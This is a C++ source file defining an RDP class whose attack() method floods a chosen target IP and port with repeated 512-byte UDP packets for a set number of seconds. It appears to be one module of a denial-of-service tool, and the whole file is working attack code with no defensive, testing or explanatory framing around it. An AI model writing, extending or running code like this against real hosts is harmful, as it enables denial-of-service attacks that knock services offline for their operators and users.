#include "RDP.h"
#include <iostream>
#include <chrono>

RDP::RDP(const std::string& target, int port, int duration) : target(target), port(port), duration(duration) {
}

void RDP::attack() {
    char query[512] = "\x00\x00\x00\x00\x00\x00\x00\xff\x00\x00\x00\x00\x00\x00\x00\x00";
    auto start_time = std::chrono::steady_clock::now();
    while (true) {
        auto current_time = std::chrono::steady_clock::now();
        auto elapsed_time = std::chrono::duration_cast<std::chrono::seconds>(current_time - start_time).count();
        if (elapsed_time >= duration) {
            break;
        }

        SOCKET sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);  // Using UDP instead of TCP
        if (sock == INVALID_SOCKET) {
            std::cerr << "Socket creation failed: " << WSAGetLastError() << std::endl;
            continue;
        }

        struct sockaddr_in server;
        server.sin_family = AF_INET;
        inet_pton(AF_INET, target.c_str(), &server.sin_addr);
        server.sin_port = htons(port);

        int sendResult = sendto(sock, query, sizeof(query), 0, (struct sockaddr*)&server, sizeof(server));
        if (sendResult == SOCKET_ERROR) {
            std::cerr << "Failed to send packet: " << WSAGetLastError() << std::endl;
        }
        /*else {
            std::cout << "Sent " << sendResult << " bytes via UDP" << std::endl;
        }*/

        closesocket(sock);
    }
}
